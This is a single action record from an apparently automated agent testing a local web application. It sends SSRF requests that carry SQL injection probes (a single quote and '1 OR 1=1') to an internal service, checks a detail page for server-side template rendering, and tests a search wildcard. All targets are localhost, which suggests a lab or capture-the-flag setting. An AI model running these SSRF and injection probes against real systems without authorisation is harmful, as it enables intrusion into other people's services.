# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"ssrf_transfer_quote","params":{"form":{"url":"http://127.0.0.1:4455/sku_transfer?sku=%27"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"内部接口单引号错误探测","tool_name":"do_http_request"},{"identifier":"ssrf_transfer_bool","params":{"form":{"url":"http://127.0.0.1:4455/sku_transfer?sku=1%20OR%201=1"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"内部接口布尔注入探测","tool_name":"do_http_request"},{"identifier":"detail_id2_render","params":{"query":{"id":"2"},"timeout":15,"url":"http://127.0.0.1:8081/sku_product_detail.php"},"reason":"查看详情页是否渲染存储的模板表达式","tool_name":"do_http_request"},{"identifier":"search_percent_two_rows","params":{"form":{"search":"%"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"两行数据下验证 LIKE 通配符行为","tool_name":"do_http_request"}],"identifier":"probe_internal_quote_and_detail"}
```

